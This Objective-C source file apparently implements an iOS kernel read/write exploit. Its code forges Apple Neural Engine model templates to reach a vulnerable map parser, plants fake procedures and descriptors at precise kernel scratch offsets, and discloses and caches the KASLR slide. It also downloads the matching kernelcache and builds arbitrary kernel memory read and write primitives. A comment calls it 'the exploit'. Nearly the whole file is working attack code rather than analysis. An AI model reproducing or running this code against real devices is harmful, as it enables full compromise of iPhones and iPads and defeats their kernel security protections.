#import "krw_internal.h"

#import "kaslr_slide.h"
#import "grabkernel.h"
#import "hwx_layout.h"
#import "transport.h"
#import "target_profile.h"

#import <CommonCrypto/CommonDigest.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach.h>
#import <mach/mach_host.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <string.h>
#import <unistd.h>

static NSString *const KRWErrorDomain = @"com.0xjohnny.krw";

static const uint64_t kScratchChildAOffset = 0x800ULL;
static const uint64_t kScratchChildBOffset = 0xa00ULL;
static const uint64_t kScratchAuxOffset = 0xc00ULL;
static const uint64_t kReadAuxLinkOffset = 0x2748ULL;
static const uint64_t kReadEnvelopeOffset = 0x2750ULL;
// H18's native type-1 descriptors are required to reach the vulnerable map
// classifier.  A second class-4 pair temporarily restores x19 from this tiny
// scratch procedure, whose sole type-10 descriptor takes the no-output helper
// path after the target has been cleared.  Keep it below the Duo read relay's
// post-object link at +0x2710.
static const uint64_t kZeroRedirectProcedureOffset = 0x2500ULL;
static const uint64_t kZeroRedirectVectorOffset = 0x2620ULL;
static const uint64_t kZeroRedirectDescriptorOffset = 0x2640ULL;
// Keep every long-lived exact-write object inside the profile's dedicated
// 0x3000-byte writable scratch window.  On targets whose graphics trace ring
// is live, the profile points at separately verified anonymous padding.
static const uint64_t kExactFakeProcedureOffset = 0x2b38ULL;
static const uint64_t kExactFakeContextOffset = 0x2d30ULL;
static const uint64_t kExactStateVectorOffset = 0x2e10ULL;
static const uint64_t kExactStateVectorEndOffset = 0x2e60ULL;
// The read context ends below +0x6fa and child A begins at +0x800.  Use the
// inert gap between them for one private 16-byte parser cache per procedure.
// The input parser publishes fields +4/+8, the output parser publishes +0xc,
// and the caller sets bit 0 only after both are coherent.  Sharing one cache
// across procedure ids lets a later procedure reuse another procedure's live
// output index, which is not valid for its freshly constructed record vector.
static const uint64_t kExactStateOffset = 0x700ULL;
static const NSUInteger kExactStateCount = 9;
static const NSUInteger kExactStateRecordCount = kExactStateCount;
static const uint64_t kExactStateStride = 0x10ULL;
// The exact carrier exposes one forged output descriptor.  Retain two pointer
// slots because the read carrier temporarily borrows +0x2748/+0x2750; repair
// both before the next exact write, while the output parser consumes slot zero.
static const uint64_t kExactDescriptorVectorOffset = 0x2748ULL;
static const NSUInteger kExactBindVectorCapacity = 2;
// H16/H11/H18 parser paths have a second, independent bind-validation vector
// at procedure +0x160. Its type-10 sentinel must not reuse the exact output
// descriptor: doing so also aliases metadata type +0x08 onto fake-context
// state +0x1d8 and prevents the subtype-5 value from reaching procedure
// accumulator +0x1f0.
static const uint64_t kExactBindSentinelVectorOffset = 0x2880ULL;
static const uint64_t kExactBindSentinelDescriptorOffset = 0x28a0ULL;
static const uint64_t kExactBindSentinelMetadataOffset = 0x2920ULL;
static const uint64_t kExactDescriptorOffset = 0x2e80ULL;
static const uint64_t kExactMetadataVectorOffset = 0x2ef8ULL;
static const uint64_t kExactMetadataOffset = 0x2f00ULL;
static const uint64_t kExactTriplesOffset = 0x2f58ULL;
// Keep the combined vector/hash header and its record buffer in the protected
// gap between the bind sentinel and fake procedure.  H18 runtime register
// evidence at d39dac shows one 0x30-byte record is appended on this path.
static const uint64_t kExactLogVectorOffset = 0x2980ULL;
static const uint64_t kExactLogBufferOffset = 0x29d0ULL;
static const uint64_t kExactLogRecordSize = 0x30ULL;
static const uint64_t kExactScratchEndOffset = 0x2fe8ULL;
// Reversible scratch window in the inert gap after the read caller's final
// pointer pair and before the packed exact procedure.  The read carrier treats
// target-0x40 as an envelope and dereferences through target+0x28. Reserve a
// complete 0x40-byte guarded span instead of placing the cell at the end of
// mapped scratch.
static const uint64_t kReversibleScratchOffset = 0x2810ULL;
static const uint64_t kReversibleScratchSpan = 0x40ULL;
static const unsigned kKASLRDisclosureTimeoutSeconds = 60;
static const NSUInteger kHostVMInfo64PrimeCalls = 16;
static const NSTimeInterval kActivationQuiesceTimeout = 180.0;

// The H18 carrier has one native subtype-2 type-1 descriptor in each
// procedure.  The redirect maps are a common t0/terminal pair at record 9;
// their assignments restore the scratch procedure pointer through saved x19.
static const NSUInteger kH18ZeroDescriptorOffsets[2] = {0x4f40, 0x6064};
static const NSUInteger kH18ZeroRedirectLowMapOffsets[2] = {
    0x4204, 0x5328,
};
static const NSUInteger kH18ZeroRedirectHighMapOffsets[2] = {
    0x40d0, 0x51f4,
};
// write_max_template contains one subtype-5 scalar in each native procedure.
// The validated route reaches the final C procedure at 0x6aa8. The other two
// slots must remain zero. Each high word is eight bytes after its low word.
static const NSUInteger kMaxWriteValueLowOffsets[3] = {
    0x6aa8, 0x5cc8, 0x4ca0,
};

_Static_assert(sizeof(vm_statistics64_data_t) == 0x1a0,
               "24B156 HOST_VM_INFO64 layout changed");
_Static_assert(HOST_VM_INFO64_COUNT == 0x68,
               "24B156 HOST_VM_INFO64 count changed");
_Static_assert(HOST_EXTMOD_INFO64_COUNT == 0x0c,
               "HOST_EXTMOD_INFO64 count changed");

static BOOL IsCanonicalKernelAddress(uint64_t address) {
    // Kernel MTE logical tags occupy bits 59:56. Normalize only that nibble
    // for the range check while retaining the original tagged address for IO.
    uint64_t normalized = address | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) ==
        0xffff800000000000ULL;
}

static NSString *Hex64(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

static BOOL UsesComposedExactWrite(const KRWTargetProfile *profile) {
    return profile && profile->transientZeroWrite;
}

static void FsyncParentDirectory(NSURL *url) {
    NSURL *parent = [url URLByDeletingLastPathComponent];
    int fd = open(parent.fileSystemRepresentation, O_RDONLY);
    if (fd >= 0) {
        fsync(fd);
        fcntl(fd, F_FULLFSYNC, 0);
        close(fd);
    }
}

static BOOL DurableSyncFD(int fd) {
    if (fsync(fd) != 0) return NO;
    if (fcntl(fd, F_FULLFSYNC, 0) == 0) return YES;
    return errno == EINVAL || errno == ENOTSUP;
}

static BOOL DurableWriteData(NSURL *url, NSData *data) {
    if (!data) return NO;
    int fd = open(url.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return NO;
    const uint8_t *cursor = data.bytes;
    size_t remaining = data.length;
    BOOL ok = YES;
    while (remaining != 0) {
        ssize_t written = write(fd, cursor, remaining);
        if (written < 0 && errno == EINTR) continue;
        if (written <= 0) {
            ok = NO;
            break;
        }
        cursor += written;
        remaining -= (size_t)written;
    }
    if (ok) ok = DurableSyncFD(fd);
    close(fd);
    FsyncParentDirectory(url);
    return ok;
}

static NSString *SHA256(NSData *data) {
    if (!data || data.length > UINT32_MAX) return @"";
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:64];
    for (NSUInteger i = 0; i < sizeof(digest); ++i) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *SysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return nil;
    const uint8_t *bytes = data.bytes;
    while (size && bytes[size - 1] == 0) --size;
    return [[NSString alloc] initWithBytes:bytes length:size
                                  encoding:NSUTF8StringEncoding];
}

static NSData *HostVMInfo64Copy(NSUInteger calls,
                                kern_return_t *lastReturn,
                                mach_msg_type_number_t *lastCount) {
    if (calls == 0) calls = 1;
    vm_statistics64_data_t stats = {0};
    kern_return_t kr = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger i = 0; i < calls; ++i) {
        memset(&stats, 0, sizeof(stats));
        count = HOST_VM_INFO64_COUNT;
        kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                               (host_info64_t)&stats, &count);
        if (kr != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) break;
    }
    if (lastReturn) *lastReturn = kr;
    if (lastCount) *lastCount = count;
    if (kr != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) return nil;
    return [NSData dataWithBytes:&stats length:sizeof(stats)];
}

static NSString *CanonicalUUIDString(NSString *candidate) {
    if (![candidate isKindOfClass:NSString.class] || !candidate.length) return nil;
    NSUUID *uuid = [[NSUUID alloc] initWithUUIDString:candidate];
    return uuid.UUIDString;
}

static NSDictionary<NSString *, id> *CurrentBootBinding(void) {
    NSMutableDictionary<NSString *, id> *binding = [NSMutableDictionary dictionary];
    NSString *deviceSession = CanonicalUUIDString(SysctlString("kern.bootsessionuuid"));
    if (deviceSession) binding[@"boot_session"] = deviceSession;

    struct timeval bootTime = {0};
    size_t size = sizeof(bootTime);
    if (sysctlbyname("kern.boottime", &bootTime, &size, NULL, 0) == 0 &&
        size == sizeof(bootTime) && bootTime.tv_sec > 0) {
        binding[@"boot_time_sec"] = @((long long)bootTime.tv_sec);
        binding[@"boot_time_usec"] = @((int)bootTime.tv_usec);
    }
    return binding;
}

static BOOL BootBindingMatches(NSDictionary<NSString *, id> *cached,
                               NSDictionary<NSString *, id> *current) {
    BOOL matched = NO;
    NSNumber *currentSec = current[@"boot_time_sec"];
    NSNumber *currentUsec = current[@"boot_time_usec"];
    if (currentSec && currentUsec) {
        NSNumber *cachedSec = cached[@"boot_time_sec"];
        NSNumber *cachedUsec = cached[@"boot_time_usec"];
        if (![cachedSec isKindOfClass:NSNumber.class] ||
            ![cachedUsec isKindOfClass:NSNumber.class] ||
            cachedSec.longLongValue != currentSec.longLongValue ||
            cachedUsec.intValue != currentUsec.intValue) {
            return NO;
        }
        matched = YES;
    }
    NSString *currentSession = current[@"boot_session"];
    NSString *cachedSession = cached[@"boot_session"];
    if (currentSession) {
        if (cachedSession && ![cachedSession isEqualToString:currentSession]) return NO;
        if (cachedSession) matched = YES;
    }
    return matched;
}

static BOOL ValidSlideFields(const KRWTargetProfile *profile,
                             uint64_t slide,
                             uint64_t base,
                             uint64_t imageSize) {
    if (!profile) return NO;
    uint64_t expectedBase = 0;
    return !__builtin_add_overflow(profile->staticKernelBase, slide,
                                   &expectedBase) &&
        slide && slide < 0x100000000ULL && !(slide & 0x3fff) &&
        base == expectedBase && imageSize == profile->imageSize;
}

static uint32_t Read32(NSData *data, NSUInteger offset) {
    uint32_t value = 0;
    if (offset <= data.length && sizeof(value) <= data.length - offset) {
        memcpy(&value, (const uint8_t *)data.bytes + offset, sizeof(value));
    }
    return value;
}

static uint64_t Read64(NSData *data, NSUInteger offset) {
    uint64_t value = 0;
    if (offset <= data.length && sizeof(value) <= data.length - offset) {
        memcpy(&value, (const uint8_t *)data.bytes + offset, sizeof(value));
    }
    return value;
}

static BOOL Write32(NSMutableData *data, NSUInteger offset, uint32_t value) {
    if (offset > data.length || sizeof(value) > data.length - offset) return NO;
    memcpy((uint8_t *)data.mutableBytes + offset, &value, sizeof(value));
    return YES;
}

static BOOL Write64(NSMutableData *data, NSUInteger offset, uint64_t value) {
    if (offset > data.length || sizeof(value) > data.length - offset) return NO;
    memcpy((uint8_t *)data.mutableBytes + offset, &value, sizeof(value));
    return YES;
}

static BOOL UsesH12NativeReadCarrier(const KRWTargetProfile *profile) {
    return profile && profile->readTemplate &&
        strcmp(profile->readTemplate, "read_h12_template") == 0;
}

static BOOL H12NativeReadCarrierMatchesProfile(
    NSData *source,
    const KRWTargetProfile *profile,
    const KRWHWXNativeReadLayout *layout) {
    if (!profile || !layout || !layout->vectorCapacityRecords) return NO;
    const uint32_t expectedPlanes[KRWHWXNativeReadMapCount] = {
        profile->readSinkLowPlane, 251,
        profile->readSinkHighPlane, 252,
    };
    uint32_t groupSymbol = 0;
    for (NSUInteger index = 0;
         index < KRWHWXNativeReadMapCount; ++index) {
        NSUInteger map = layout->mapFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map) return NO;
        uint32_t mapType = Read32(source, map + 0x34);
        uint32_t family = mapType >> 16;
        uint32_t mapGroup = Read32(source, map + 0xd8);
        if (Read32(source, map + 0x24) != 4 ||
            (family != 6 && family != 8) ||
            Read32(source, map + 0x64) != expectedPlanes[index] ||
            Read32(source, map + 0x9c) != 0 ||
            Read32(source, map + 0xb8) != 0 ||
            (index && mapGroup != groupSymbol)) {
            return NO;
        }
        groupSymbol = mapGroup;
    }
    return YES;
}

static BOOL PatchH12NativeReadCarrier(NSData *source,
                                      NSMutableData *model,
                                      const KRWTargetProfile *profile,
                                      const KRWHWXNativeReadLayout *layout,
                                      uint64_t relay,
                                      uint64_t context) {
    if (!H12NativeReadCarrierMatchesProfile(source, profile, layout)) {
        return NO;
    }
    uint32_t assignments[KRWHWXNativeReadMapCount] = {
        (uint32_t)relay,
        (uint32_t)context,
        (uint32_t)(relay >> 32),
        (uint32_t)(context >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXNativeReadMapCount; ++index) {
        NSUInteger map = layout->mapFileOffsets[index];
        if (!Write32(model, map + 0x9c, assignments[index])) {
            return NO;
        }
    }
    return YES;
}

static BOOL GenericReadCarrierMatchesProfile(
    NSData *source,
    const KRWTargetProfile *profile,
    const KRWHWXGenericReadLayout *layout) {
    if (!source || !profile || !layout ||
        layout->sourceRunLength < KRWHWXGenericReadPromotedMapCount ||
        !layout->vectorCapacityRecords ||
        layout->commonInputIndex >= layout->vectorCapacityRecords ||
        profile->readSinkLowPlane == UINT32_MAX ||
        profile->readSinkHighPlane != profile->readSinkLowPlane + 1) {
        return NO;
    }

    uint32_t promotedSymbols[KRWHWXGenericReadPromotedMapCount] = {0};
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadPromotedMapCount; ++index) {
        NSUInteger map = layout->promotedMapFileOffsets[index];
        NSUInteger prefixRelocation =
            layout->promotedPrefixRelocationFileOffsets[index];
        NSUInteger groupRelocation =
            layout->promotedGroupRelocationFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map ||
            prefixRelocation > source.length ||
            8 > source.length - prefixRelocation ||
            groupRelocation > source.length ||
            8 > source.length - groupRelocation) {
            return NO;
        }
        uint32_t prefixSymbol = Read32(source, map + 0x58);
        uint32_t groupSymbol = Read32(source, map + 0xd8);
        uint32_t assignment = Read32(source, map + 0x9c);
        if (Read32(source, map + 0x24) != 4 ||
            Read32(source, map + 0x34) != 0x00060001 ||
            prefixSymbol != groupSymbol || assignment == 0 ||
            Read32(source, map + 0xb8) != assignment ||
            Read32(source, prefixRelocation + 4) !=
                (0x0d000000U | prefixSymbol) ||
            Read32(source, groupRelocation + 4) !=
                (0x0d000000U | groupSymbol)) {
            return NO;
        }
        promotedSymbols[index] = groupSymbol;
    }
    if (promotedSymbols[0] == promotedSymbols[1] ||
        promotedSymbols[0] == layout->commonSymbol ||
        promotedSymbols[1] == layout->commonSymbol) {
        return NO;
    }

    const uint32_t expectedTypes[KRWHWXGenericReadCommonMapCount] = {
        0x00080002, 0x00080001,
    };
    uint32_t commonLowPlane = 0;
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadCommonMapCount; ++index) {
        NSUInteger map = layout->commonMapFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map ||
            Read32(source, map + 0x24) != 4 ||
            Read32(source, map + 0x34) != expectedTypes[index] ||
            Read32(source, map + 0x58) != layout->commonSymbol ||
            Read32(source, map + 0xd8) != layout->commonSymbol ||
            Read32(source, map + 0xb8) != 0) {
            return NO;
        }
        uint32_t plane = Read32(source, map + 0x64);
        if (index == 0) {
            commonLowPlane = plane;
        } else if (commonLowPlane == UINT32_MAX ||
                   plane != commonLowPlane + 1) {
            return NO;
        }
    }
    return YES;
}

static BOOL PatchGenericReadCarrier(
    NSData *source,
    NSMutableData *model,
    const KRWTargetProfile *profile,
    const KRWHWXGenericReadLayout *layout,
    uint64_t relay,
    uint64_t context) {
    if (!GenericReadCarrierMatchesProfile(source, profile, layout)) return NO;

    const uint32_t promotedPlanes[KRWHWXGenericReadPromotedMapCount] = {
        profile->readSinkLowPlane, profile->readSinkHighPlane,
    };
    const uint32_t promotedAssignments[KRWHWXGenericReadPromotedMapCount] = {
        (uint32_t)relay, (uint32_t)(relay >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadPromotedMapCount; ++index) {
        NSUInteger map = layout->promotedMapFileOffsets[index];
        if (!Write32(model, map + 0x34, 0x00080001) ||
            !Write32(model, map + 0x58, layout->commonSymbol) ||
            !Write32(model, map + 0x64, promotedPlanes[index]) ||
            !Write32(model, map + 0x9c, promotedAssignments[index]) ||
            !Write32(model, map + 0xb8, 0) ||
            !Write32(model, map + 0xd8, layout->commonSymbol) ||
            !Write32(model,
                     layout->promotedPrefixRelocationFileOffsets[index] + 4,
                     0x0d000000U | layout->commonSymbol) ||
            !Write32(model,
                     layout->promotedGroupRelocationFileOffsets[index] + 4,
                     0x0d000000U | layout->commonSymbol)) {
            return NO;
        }
    }

    const uint32_t commonPlanes[KRWHWXGenericReadCommonMapCount] = {251, 252};
    const uint32_t commonAssignments[KRWHWXGenericReadCommonMapCount] = {
        (uint32_t)context, (uint32_t)(context >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadCommonMapCount; ++index) {
        NSUInteger map = layout->commonMapFileOffsets[index];
        if (!Write32(model, map + 0x64, commonPlanes[index]) ||
            !Write32(model, map + 0x9c, commonAssignments[index]) ||
            !Write32(model, map + 0xb8, 0)) {
            return NO;
        }
    }
    return YES;
}

static BOOL RelayBytesEqual(NSData *left, NSData *right,
                            size_t expectedSize) {
    return left.length == expectedSize && right.length == expectedSize &&
        [left isEqualToData:right];
}

@interface KRWContext (PrimitiveDispatch)
- (BOOL)aneReadAtAddress:(uint64_t)address
                  output:(void *)output
                    size:(size_t)size
                   error:(NSError **)error;
- (BOOL)aneWriteAtAddress:(uint64_t)address
                   input:(const void *)input
                    size:(size_t)size
                   error:(NSError **)error;
- (BOOL)socketCarrierReadAtAddress:(uint64_t)address
                           output:(void *)output
                             size:(size_t)size
                            error:(NSError **)error;
- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address
                              input:(const void *)input
                               size:(size_t)size
                              error:(NSError **)error;
@end

static BOOL KRWANEDirectRead(KRWContext *context, uint64_t address,
                             void *output, size_t size, NSError **error) {
    return [context aneReadAtAddress:address output:output size:size
                               error:error];
}

static BOOL KRWANEDirectWrite(KRWContext *context, uint64_t address,
                              const void *input, size_t size,
                              NSError **error) {
    return [context aneWriteAtAddress:address input:input size:size
                                error:error];
}

static BOOL KRWSocketRead(KRWContext *context, uint64_t address,
                          void *output, size_t size, NSError **error) {
    return [context socketCarrierReadAtAddress:address output:output
                                          size:size error:error];
}

static BOOL KRWSocketWrite(KRWContext *context, uint64_t address,
                           const void *input, size_t size, NSError **error) {
    return [context socketCarrierWriteAtAddress:address input:input
                                           size:size error:error];
}

@interface KRWContext ()
@property(nonatomic, readwrite) uint64_t slide;
@property(nonatomic, readwrite) uint64_t runtimeKernelBase;
@property(nonatomic, readwrite) uint64_t scratchAddress;
@property(nonatomic, readwrite, getter=isReady) BOOL ready;
@property(nonatomic, readwrite, copy) NSString *lastError;
@property(nonatomic, readonly) uint64_t reversibleScratchBase;
@property(nonatomic, readonly) size_t reversibleScratchSize;
- (void)emit:(NSString *)line;
- (void)selectANEDirectPrimitives;
- (BOOL)zero64AtAddress:(uint64_t)address
             loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                  error:(NSError **)error;
- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                       error:(NSError **)error;
- (BOOL)composedWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                            error:(NSError **)error;
- (BOOL)composedWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                   zeroLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)zeroLoadResult
                    maxLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)maxLoadResult
                            error:(NSError **)error;
- (BOOL)aneRead64AtAddress:(uint64_t)address
                            value:(uint64_t *)value
                            error:(NSError **)error;
- (BOOL)prepareExactWriteScratchWithError:(NSError **)error;
@end

static void KSLideLogToContext(void *opaque, const char *message) {
    if (!opaque || !message || !*message) return;
    @autoreleasepool {
        KRWContext *context = (__bridge KRWContext *)opaque;
        NSString *text = [NSString stringWithUTF8String:message];
        if (!text.length) return;
        for (NSString *line in [text componentsSeparatedByCharactersInSet:
                NSCharacterSet.newlineCharacterSet]) {
            NSString *trimmed = [line stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if (trimmed.length) {
                [context emit:[@"KASLR DISCLOSURE "
                    stringByAppendingString:trimmed]];
            }
        }
    }
}

@implementation KRWContext

#pragma mark - Lifecycle and profile

- (instancetype)initWithLogger:(krw_log_block_t _Nullable)logger {
    self = [super init];
    if (self) {
        _logger = [logger copy];
        [self resetSocketCarrierState];
        _transport = [KRWTransport new];
        _lastError = @"";
    }
    return self;
}

- (BOOL)isUniversalPrimitiveActive {
    if (!self.ready || !_readPrimitive || !_writePrimitive) return NO;
    return ![self supportsStableSocketCarrier] ||
        [self isStableSocketCarrierActive];
}

- (void)selectANEDirectPrimitives {
    _readPrimitive = KRWANEDirectRead;
    _writePrimitive = KRWANEDirectWrite;
}

- (uint64_t)reversibleScratchBase {
    uint64_t base = 0;
    uint64_t scratchEnd = 0;
    uint64_t reservedEnd = 0;
    if (!_profile || self.scratchAddress == 0 ||
        __builtin_add_overflow(self.scratchAddress,
                               kReversibleScratchOffset, &base) ||
        __builtin_add_overflow(self.scratchAddress,
                               _profile->scratchSize, &scratchEnd) ||
        __builtin_add_overflow(base, kReversibleScratchSpan, &reservedEnd) ||
        reservedEnd > scratchEnd ||
        kReadEnvelopeOffset + sizeof(uint64_t) >
            kReversibleScratchOffset ||
        kReversibleScratchOffset + kReversibleScratchSpan >
            kExactBindSentinelVectorOffset) {
        return 0;
    }
    return base;
}

- (size_t)reversibleScratchSize {
    return self.reversibleScratchBase != 0 ? kReversibleScratchSpan : 0;
}

- (NSURL *)documentsURL {
    return [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        firstObject];
}

- (NSURL *)slideCacheURL {
    return [self.documentsURL
        URLByAppendingPathComponent:@"krw-slide-cache.plist"];
}

- (NSURL *)kernelcacheCacheURL {
    NSURL *caches = [[[NSFileManager defaultManager]
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask]
        firstObject];
    NSURL *directory = [caches URLByAppendingPathComponent:@"Kernelcaches"
                                               isDirectory:YES];
    [[NSFileManager defaultManager] createDirectoryAtURL:directory
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    NSString *name = [NSString stringWithFormat:@"kernelcache.%@.im4p",
        KRWTargetProfileName(_profile)];
    return [directory URLByAppendingPathComponent:name];
}

- (NSString *)bundledKernelcachePath {
    NSArray<NSString *> *names = @[
        [NSString stringWithFormat:@"kernelcache.%@",
            KRWTargetProfileName(_profile)],
        @"kernelcache",
    ];
    for (NSString *name in names) {
        NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
        if (path.length) return path;
    }
    return nil;
}

- (BOOL)downloadKernelcacheToURL:(NSURL *)url
                         machine:(NSString *)machine
                           build:(NSString *)build {
    NSString *board = SysctlString("hw.target");
    if (!board.length) {
        [self emit:@"KASLR kernelcache download unavailable: hw.target is hidden"];
        return NO;
    }
    NSString *os = [machine.lowercaseString hasPrefix:@"ipad"] ?
        @"iPadOS" : @"iOS";
    [self emit:[NSString stringWithFormat:
        @"KASLR downloading exact %@/%@ kernelcache (board=%@)",
        machine, build, board]];
    [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    BOOL downloaded = grab_kernelcache_for(os, build, machine, board, url.path);
    NSNumber *size = nil;
    [url getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
    if (!downloaded || size.unsignedLongLongValue < (1ULL << 20)) {
        [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
        [self emit:@"KASLR kernelcache download failed"];
        return NO;
    }
    [url setResourceValue:@YES forKey:NSURLIsExcludedFromBackupKey error:nil];
    [self emit:[NSString stringWithFormat:
        @"KASLR kernelcache downloaded (%llu bytes)",
        size.unsignedLongLongValue]];
    return YES;
}

- (void)storeSlide:(uint64_t)slide
               base:(uint64_t)base
          imageSize:(uint64_t)imageSize
            machine:(NSString *)machine
              build:(NSString *)build
            binding:(NSDictionary<NSString *, id> *)binding {
    if (!binding.count) {
        [self emit:@"KASLR cache unavailable without a stable boot binding"];
        return;
    }
    NSMutableDictionary<NSString *, id> *record = [@{
        @"schema": @1,
        @"machine": machine,
        @"build": build,
        @"profile": KRWTargetProfileName(_profile),
        @"static_base": @(_profile->staticKernelBase),
        @"slide": @(slide),
        @"runtime_base": @(base),
        @"image_size": @(imageSize),
    } mutableCopy];
    [record addEntriesFromDictionary:binding];
    NSURL *url = self.slideCacheURL;
    NSData *plist = [NSPropertyListSerialization
        dataWithPropertyList:record
                      format:NSPropertyListBinaryFormat_v1_0
                     options:0
                       error:nil];
    BOOL durable = plist && DurableWriteData(url, plist);
    [self emit:durable ? @"KASLR cache saved" : @"KASLR cache save failed"];
}

- (void)emit:(NSString *)line {
    if (_logger) _logger(line ?: @"");
}

- (BOOL)fail:(NSString *)message code:(NSInteger)code error:(NSError **)error {
    self.lastError = message ?: @"unknown failure";
    if (error) {
        *error = [NSError errorWithDomain:KRWErrorDomain code:code
            userInfo:@{NSLocalizedDescriptionKey: self.lastError}];
    }
    return NO;
}

- (NSData *)templateNamed:(NSString *)name
                    length:(NSUInteger)length
                       sha:(NSString *)expectedSHA
                     error:(NSError **)error {
    // Standalone builds keep templates in the app bundle. An embedded library
    // can keep them beside its own binary. Check that bundle first, then use
    // the app bundle so neither layout needs a build-specific code path.
    NSURL *url = [[NSBundle bundleForClass:self.class]
        URLForResource:name withExtension:@"hwx"];
    if (!url) url = [NSBundle.mainBundle URLForResource:name withExtension:@"hwx"];
    NSData *data = url ? [NSData dataWithContentsOfURL:url] : nil;
    if (!data || data.length != length || ![SHA256(data) isEqualToString:expectedSHA]) {
        [self fail:[NSString stringWithFormat:@"template %@ identity mismatch", name]
              code:10 error:error];
        return nil;
    }
    uint32_t sourceSubtype = Read32(data, 8);
    if (Read32(data, 0) != 0xbeefface || Read32(data, 4) != 0x80 ||
        !_profile->hwxCPUSubtype ||
        (sourceSubtype != 7 && sourceSubtype != _profile->hwxCPUSubtype)) {
        [self fail:[NSString stringWithFormat:@"template %@ header mismatch", name]
              code:10 error:error];
        return nil;
    }
    if (sourceSubtype != _profile->hwxCPUSubtype) {
        NSMutableData *retargeted = [data mutableCopy];
        if (!Write32(retargeted, 8, _profile->hwxCPUSubtype)) {
            [self fail:[NSString stringWithFormat:
                @"template %@ architecture retarget failed", name]
                  code:10 error:error];
            return nil;
        }
        data = retargeted;
    }
    return data;
}

- (BOOL)loadTemplates:(NSError **)error {
    if (!_profile) return [self fail:@"target profile is not selected"
                                code:10 error:error];
    if (_readTemplate && _writeTemplate && _exactWriteTemplate &&
        _zeroTemplate && _zeroMapLayoutReady &&
        ((UsesH12NativeReadCarrier(_profile) &&
          _nativeReadLayoutReady) ||
         (!UsesH12NativeReadCarrier(_profile) &&
          _genericReadLayoutReady))) return YES;
    _readTemplate = [self templateNamed:@(_profile->readTemplate)
                                 length:_profile->readTemplateSize
                                    sha:@(_profile->readTemplateSHA256)
                                  error:error];
    if (!_readTemplate) return NO;
    _writeTemplate = [self templateNamed:@(_profile->writeTemplate)
                                  length:_profile->writeTemplateSize
                                     sha:@(_profile->writeTemplateSHA256)
                                   error:error];
    if (!_writeTemplate) return NO;
    // One persistent model buffer for every 80 KiB write: allocating a fresh
    // copy per write is the hot path where the exploit's own churn trips
    // libmalloc (free-block corruption) once the heap is damaged.  The
    // transport writes the buffer to a file synchronously, so reuse is safe.
    if (_writeModelScratch == nil) {
        _writeModelScratch = [_writeTemplate mutableCopy];
        if (_writeModelScratch == nil) {
            return [self fail:@"write model scratch allocation failed"
                         code:26 error:error];
        }
    }
    _exactWriteTemplate = [self templateNamed:@(_profile->exactWriteTemplate)
                                       length:_profile->exactWriteTemplateSize
                                          sha:@(_profile->exactWriteTemplateSHA256)
                                        error:error];
    if (!_exactWriteTemplate) return NO;
    _zeroTemplate = [self templateNamed:@(_profile->zeroTemplate)
                                 length:_profile->zeroTemplateSize
                                    sha:@(_profile->zeroTemplateSHA256)
                                  error:error];
    if (!_zeroTemplate) return NO;
    NSString *layoutError = nil;
    if (UsesH12NativeReadCarrier(_profile)) {
        const uint32_t requiredPlanes[KRWHWXNativeReadMapCount] = {
            _profile->readSinkLowPlane, 251,
            _profile->readSinkHighPlane, 252,
        };
        if (!KRWHWXResolveNativeReadLayout(
                _readTemplate, requiredPlanes, &_nativeReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"native read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _nativeReadLayoutReady = YES;
        memset(&_genericReadLayout, 0, sizeof(_genericReadLayout));
        _genericReadLayoutReady = NO;
    } else {
        memset(&_nativeReadLayout, 0, sizeof(_nativeReadLayout));
        _nativeReadLayoutReady = NO;
        const uint32_t requiredPlanes[KRWHWXGenericReadPlaneCount] = {
            _profile->readSinkLowPlane, _profile->readSinkHighPlane,
            251, 252,
        };
        if (!KRWHWXResolveGenericReadLayout(
                _readTemplate, requiredPlanes, &_genericReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"generic read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _genericReadLayoutReady = YES;
    }
    layoutError = nil;
